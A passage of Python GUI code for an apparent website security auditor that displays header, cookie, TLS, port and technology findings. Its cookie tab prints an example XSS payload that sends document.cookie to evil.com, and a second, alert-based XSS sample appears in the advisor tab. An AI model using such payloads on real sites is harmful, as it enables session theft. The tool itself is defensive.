                        text_color="gray", wraplength=700).pack(anchor="w", padx=15, pady=(0, 10))
    
    def _build_headers_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_headers, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        hr = r['header_results']
        
        # Score
        score_color = self.colors['green'] if hr['score'] >= 60 else self.colors['orange'] if hr['score'] >= 30 else self.colors['red']
        ctk.CTkLabel(frame, text=f"Header Security Score: {hr['score']}/{hr['max']} ({(hr['score']/hr['max']*100):.1f}%)",
                    font=("Consolas", 16, "bold"), text_color=score_color).pack(pady=10)
        
        # Each header
        for finding in hr['findings']:
            card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=10)
            card.pack(fill="x", pady=5)
            
            # Header row
            header_row = ctk.CTkFrame(card, fg_color="transparent")
            header_row.pack(fill="x", padx=15, pady=10)
            
            status_color = self.colors['green'] if finding['status'] == 'PASS' else self.colors['red']
            status_text = "✅ PASS" if finding['status'] == 'PASS' else "❌ MISSING"
            
            ctk.CTkLabel(header_row, text=finding['name'], font=("Consolas", 12, "bold"),
                        width=300, anchor="w").pack(side="left")
            ctk.CTkLabel(header_row, text=status_text, font=("Consolas", 12, "bold"),
                        text_color=status_color).pack(side="right")
            
            if finding['status'] == 'MISSING':
                # Impact
                ctk.CTkLabel(card, text="⚠️ Impact:", font=("Consolas", 10, "bold"),
                            text_color="#f39c12").pack(anchor="w", padx=15)
                ctk.CTkLabel(card, text=finding['impact'], font=("Consolas", 10),
                            text_color="gray", wraplength=700).pack(anchor="w", padx=15, pady=(0, 10))
                
                # OWASP & MITRE
                row = ctk.CTkFrame(card, fg_color="transparent")
                row.pack(fill="x", padx=15, pady=5)
                ctk.CTkLabel(row, text=f"🛡️ OWASP: {finding['owasp']}", 
                            font=("Consolas", 9), text_color="#9b59b6").pack(side="left", padx=(0, 20))
                ctk.CTkLabel(row, text=f"🎯 MITRE: {finding['mitre']}", 
                            font=("Consolas", 9), text_color="#9b59b6").pack(side="left")
                
                # Fix
                ctk.CTkLabel(card, text="🔧 How to Fix:", font=("Consolas", 10, "bold"),
                            text_color="#00d4ff").pack(anchor="w", padx=15, pady=(10, 5))
                
                fix_frame = ctk.CTkFrame(card, fg_color="#1a1a2e", corner_radius=5)
                fix_frame.pack(fill="x", padx=15, pady=(0, 10))
                
                ctk.CTkLabel(fix_frame, text="Apache:", font=("Consolas", 9, "bold"),
                            text_color="#e74c3c").pack(anchor="w", padx=10, pady=(5, 0))
                ctk.CTkLabel(fix_frame, text=finding['fix_apache'], font=("Consolas", 9),
                            text_color="gray", wraplength=650).pack(anchor="w", padx=10)
                
                ctk.CTkLabel(fix_frame, text="Nginx:", font=("Consolas", 9, "bold"),
                            text_color="#2ecc71").pack(anchor="w", padx=10, pady=(5, 0))
                ctk.CTkLabel(fix_frame, text=finding['fix_nginx'], font=("Consolas", 9),
                            text_color="gray", wraplength=650).pack(anchor="w", padx=10, pady=(0, 5))
            else:
                ctk.CTkLabel(card, text=f"Value: {finding['value'][:80]}", 
                            font=("Consolas", 9), text_color="gray").pack(anchor="w", padx=15, pady=(0, 10))
    
    def _build_cookies_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_cookies, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        c = r['cookies']
        color = self.colors.get(c['color'], 'gray')
        
        # Status Card
        card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=15)
        card.pack(fill="x", pady=20)
        
        ctk.CTkLabel(card, text=f"Cookie Security: {c['status']}", 
                    font=("Consolas", 24, "bold"), text_color=color).pack(pady=(20, 10))
        ctk.CTkLabel(card, text=c['detail'], font=("Consolas", 12)).pack(pady=(0, 20))
        
        # Score
        ctk.CTkLabel(card, text=f"Score: {c['score']}/15", 
                    font=("Consolas", 14), text_color=color).pack(pady=(0, 20))
        
        # Explanation
        ctk.CTkLabel(frame, text="📚 Cookie Security Explained", 
                    font=("Consolas", 14, "bold"), text_color="#00d4ff").pack(anchor="w", pady=(20, 10))
        
        explanations = [
            ("Secure Flag", "Cookie only sent over HTTPS connections", "Prevents cookie theft over HTTP"),
            ("HttpOnly Flag", "Cookie not accessible via JavaScript", "Prevents XSS cookie theft"),
            ("SameSite Flag", "Cookie not sent in cross-site requests", "Prevents CSRF attacks")
        ]
        
        for name, desc, protection in explanations:
            row = ctk.CTkFrame(frame, fg_color="#1a1a2e", corner_radius=8)
            row.pack(fill="x", pady=3)
            
            ctk.CTkLabel(row, text=name, font=("Consolas", 11, "bold"),
                        width=150, anchor="w").pack(side="left", padx=15, pady=10)
            ctk.CTkLabel(row, text=desc, font=("Consolas", 10),
                        text_color="gray", wraplength=400).pack(side="left", padx=10)
            ctk.CTkLabel(row, text=f"🛡️ {protection}", font=("Consolas", 9),
                        text_color="#2ecc71").pack(side="right", padx=15)
        
        # Attack scenario
        if c['status'] in ['WEAK', 'ERROR']:
            ctk.CTkLabel(frame, text="\n⚠️ Attack Scenario", 
                        font=("Consolas", 14, "bold"), text_color="#e74c3c").pack(anchor="w", pady=(20, 10))
            
            attack = ctk.CTkFrame(frame, fg_color="#2c0b0e", corner_radius=10)
            attack.pack(fill="x", pady=5)
            
            ctk.CTkLabel(attack, text="Without Secure & HttpOnly flags, an attacker can:", 
                        font=("Consolas", 10), text_color="#e74c3c").pack(anchor="w", padx=15, pady=(10, 5))
            ctk.CTkLabel(attack, text="  1. Steal session cookies via XSS: <script>fetch('http://evil.com?c='+document.cookie)</script>", 
                        font=("Consolas", 9), text_color="gray").pack(anchor="w", padx=15)
            ctk.CTkLabel(attack, text="  2. Hijack user sessions and impersonate victims", 
                        font=("Consolas", 9), text_color="gray").pack(anchor="w", padx=15, pady=(0, 10))
    
    def _build_ssl_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_ssl, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        ssl = r['ssl']
        tls = r['tls']
        
        # SSL Status
        if ssl.get('valid'):
            card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=15)
            card.pack(fill="x", pady=10)
            
            ctk.CTkLabel(card, text="🔐 SSL Certificate Valid", 
                        font=("Consolas", 18, "bold"), text_color="#2ecc71").pack(pady=(15, 10))
            
            details = [
                ("Subject", ssl.get('subject', 'Unknown')),
                ("Issuer", ssl.get('issuer', 'Unknown')),
                ("Version", ssl.get('version', 'Unknown')),
                ("Serial", ssl.get('serial_number', 'Unknown')),
                ("Expiry", f"{ssl.get('days_until_expiry', 0)} days remaining"),
            ]
            
            for label, value in details:
                row = ctk.CTkFrame(card, fg_color="transparent")
                row.pack(fill="x", padx=20, pady=2)
                ctk.CTkLabel(row, text=f"{label}:", font=("Consolas", 10, "bold"),
                            width=120, anchor="w").pack(side="left")
                ctk.CTkLabel(row, text=str(value), font=("Consolas", 10)).pack(side="left")
            
            if ssl.get('is_self_signed'):
                ctk.CTkLabel(card, text="⚠️ WARNING: Self-signed certificate!", 
                            font=("Consolas", 11, "bold"), text_color="#e74c3c").pack(pady=10)
            
            ctk.CTkLabel(card, text=f"Days Until Expiry: {ssl.get('days_until_expiry', 0)}", 
                        font=("Consolas", 11), 
                        text_color="#e74c3c" if ssl.get('days_until_expiry', 0) < 30 else "#2ecc71").pack(pady=(10, 15))
        else:
            card = ctk.CTkFrame(frame, fg_color="#2c0b0e", corner_radius=15)
            card.pack(fill="x", pady=10)
            
            ctk.CTkLabel(card, text="❌ SSL Certificate Error", 
                        font=("Consolas", 18, "bold"), text_color="#e74c3c").pack(pady=15)
            ctk.CTkLabel(card, text=ssl.get('error', 'Unknown error'), 
                        font=("Consolas", 10), text_color="gray").pack(pady=(0, 15))
        
        # TLS Section
        ctk.CTkLabel(frame, text="🔒 TLS Configuration", 
                    font=("Consolas", 16, "bold"), text_color="#00d4ff").pack(anchor="w", pady=(20, 10))
        
        tls_card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=10)
        tls_card.pack(fill="x", pady=5)
        
        ctk.CTkLabel(tls_card, text=f"Best Version: {tls.get('best', 'Unknown')}", 
                    font=("Consolas", 12)).pack(anchor="w", padx=15, pady=(10, 5))
        
        display_names = {'TLSv1_3': 'TLSv1.3', 'TLSv1_2': 'TLSv1.2', 'TLSv1_1': 'TLSv1.1', 'TLSv1': 'TLSv1.0'}
        for version, supported in tls.get('versions', {}).items():
            color = "#2ecc71" if supported else "#e74c3c"
            text = "✅ Supported" if supported else "❌ Not Supported"
            ctk.CTkLabel(tls_card, text=f"  {display_names.get(version, version)}: {text}", 
                        font=("Consolas", 10), text_color=color).pack(anchor="w", padx=30)
        
        ctk.CTkLabel(tls_card, text=f"\nTLS Score: {tls.get('score', 0)}/100", 
                    font=("Consolas", 11, "bold")).pack(anchor="w", padx=15, pady=(10, 15))
    
    def _build_ports_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_ports, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        ports = r['ports']
        
        if not ports:
            ctk.CTkLabel(frame, text="No common ports open or scan failed", 
                        font=("Consolas", 14), text_color="gray").pack(pady=50)
            return
        
        ctk.CTkLabel(frame, text=f"🚪 Open Ports Found: {len(ports)}", 
                    font=("Consolas", 16, "bold"), text_color="#00d4ff").pack(anchor="w", pady=(10, 20))
        
        for p in ports:
            color = "#e74c3c" if p['risk'] == 'CRITICAL' else "#f39c12" if p['risk'] == 'HIGH' else "#2ecc71"
            
            card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=10)
            card.pack(fill="x", pady=5)
            
            header = ctk.CTkFrame(card, fg_color="transparent")
            header.pack(fill="x", padx=15, pady=10)
            
            ctk.CTkLabel(header, text=f"Port {p['port']}", 
                        font=("Consolas", 14, "bold"), width=100).pack(side="left")
            ctk.CTkLabel(header, text=p['service'], 
                        font=("Consolas", 12)).pack(side="left", padx=10)
            ctk.CTkLabel(header, text=f"Risk: {p['risk']}", 
                        font=("Consolas", 12, "bold"), text_color=color).pack(side="right")
            
            ctk.CTkLabel(card, text=f"💡 {p['recommendation']}", 
                        font=("Consolas", 10), text_color="#00d4ff", wraplength=700).pack(anchor="w", padx=15, pady=(0, 10))
    
    def _build_tech_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_tech, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        tech = r['tech']
        
        if not tech:
            ctk.CTkLabel(frame, text="No technology detected", 
                        font=("Consolas", 14), text_color="gray").pack(pady=50)
            return
        
        ctk.CTkLabel(frame, text="💻 Technology Fingerprinting", 
                    font=("Consolas", 16, "bold"), text_color="#00d4ff").pack(anchor="w", pady=(10, 20))
        
        for category, value in tech.items():
            card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=10)
            card.pack(fill="x", pady=5)
            
            row = ctk.CTkFrame(card, fg_color="transparent")
            row.pack(fill="x", padx=15, pady=10)
            
            ctk.CTkLabel(row, text=category, font=("Consolas", 12, "bold"),
                        width=150, anchor="w").pack(side="left")
            ctk.CTkLabel(row, text=value, font=("Consolas", 12),
                        text_color="#9b59b6").pack(side="left")
    
    def _build_ai_tab(self, r):
        frame = ctk.CTkScrollableFrame(self.tab_ai, fg_color="transparent")
        frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        ctk.CTkLabel(frame, text="🤖 AI Security Advisor", 
                    font=("Consolas", 20, "bold"), text_color="#00d4ff").pack(pady=(10, 20))
        
        # Critical findings
        critical = []
        
        # URL issues
        for item in r['url_analysis']:
            if item['status'] in ['SUSPICIOUS', 'UNSAFE']:
                critical.append({
                    'title': f"URL {item['status']}: {item['check']}",
                    'why': item['detail'],
                    'attack': "Attackers can use fake domains to steal credentials",
                    'fix': "Always verify URL before entering sensitive data",
                    'severity': 'HIGH'
                })
        
        # Header issues
        for f in r['header_results']['findings']:
            if f['status'] == 'MISSING' and f['severity'] in ['HIGH', 'MEDIUM']:
                critical.append({
                    'title': f"Missing {f['name']}",
                    'why': f['impact'],
                    'attack': f"Without this header, {f['mitre']} attacks are possible",
                    'fix': f['recommendation'],
                    'severity': f['severity']
                })
        
        # Cookie issues
        if r['cookies']['status'] == 'WEAK':
            critical.append({
                'title': "Weak Cookie Security",
                'why': "Cookies lack Secure, HttpOnly, or SameSite flags",
                'attack': "XSS can steal session cookies: <script>alert(document.cookie)</script>",
                'fix': "Set all cookies with Secure; HttpOnly; SameSite=Strict",
                'severity': 'HIGH'
            })
        
        # SSL issues
        if not r['ssl'].get('valid'):
            critical.append({
                'title': "SSL Certificate Invalid",
                'why': r['ssl'].get('error', 'Certificate error'),
                'attack': "Man-in-the-middle attacks can intercept traffic",
                'fix': "Install valid SSL certificate from trusted CA",
                'severity': 'CRITICAL'
            })
        
        # Port issues
        for p in r['ports']:
            if p['risk'] in ['CRITICAL', 'HIGH']:
                critical.append({
                    'title': f"Dangerous Port Open: {p['port']}/{p['service']}",
                    'why': f"{p['service']} exposed to internet",
                    'attack': f"Attackers can exploit {p['service']} vulnerabilities",
                    'fix': p['recommendation'],
                    'severity': p['risk']
                })
        
        if not critical:
            ctk.CTkLabel(frame, text="✅ No critical issues found!", 
                        font=("Consolas", 16), text_color="#2ecc71").pack(pady=50)
            return
        
        for issue in critical:
            color = "#e74c3c" if issue['severity'] == 'CRITICAL' else "#f39c12" if issue['severity'] == 'HIGH' else "#3498db"
            
            card = ctk.CTkFrame(frame, fg_color="#16213e", corner_radius=10)
            card.pack(fill="x", pady=10)
            
            # Header
            header = ctk.CTkFrame(card, fg_color="#2c0b0e" if issue['severity'] == 'CRITICAL' else "#1a1a2e", 
                               corner_radius=5)
            header.pack(fill="x", padx=10, pady=(10, 0))
            
            ctk.CTkLabel(header, text=f"🔴 {issue['title']}", 
                        font=("Consolas", 13, "bold"), text_color=color).pack(anchor="w", padx=10, pady=10)
            
            # Why dangerous
            ctk.CTkLabel(card, text="⚠️ Why Dangerous?", 
                        font=("Consolas", 10, "bold"), text_color="#f39c12").pack(anchor="w", padx=15, pady=(10, 5))
            ctk.CTkLabel(card, text=issue['why'], 
                        font=("Consolas", 10), text_color="gray", wraplength=700).pack(anchor="w", padx=15)
            
            # Attack example
            ctk.CTkLabel(card, text="💥 Example Attack:", 
                        font=("Consolas", 10, "bold"), text_color="#e74c3c").pack(anchor="w", padx=15, pady=(10, 5))
            attack_frame = ctk.CTkFrame(card, fg_color="#1a1a2e", corner_radius=5)
            attack_frame.pack(fill="x", padx=15, pady=(0, 10))
            ctk.CTkLabel(attack_frame, text=issue['attack'], 
                        font=("Consolas", 9), text_color="gray", wraplength=650).pack(anchor="w", padx=10, pady=10)
            
            # Fix
            ctk.CTkLabel(card, text="🔧 How to Fix:", 
                        font=("Consolas", 10, "bold"), text_color="#00d4ff").pack(anchor="w", padx=15, pady=(10, 5))
            fix_frame = ctk.CTkFrame(card, fg_color="#0d2818", corner_radius=5)
            fix_frame.pack(fill="x", padx=15, pady=(0, 10))
            ctk.CTkLabel(fix_frame, text=issue['fix'], 
                        font=("Consolas", 9), text_color="#2ecc71", wraplength=650).pack(anchor="w", padx=10, pady=10)
            
            # Severity badge
            ctk.CTkLabel(card, text=f"Severity: {issue['severity']}", 
                        font=("Consolas", 10, "bold"), text_color=color).pack(anchor="e", padx=15, pady=(0, 10))


if __name__ == "__main__":
    app = SecureBrowserAuditorAdvanced()
    app.mainloop()
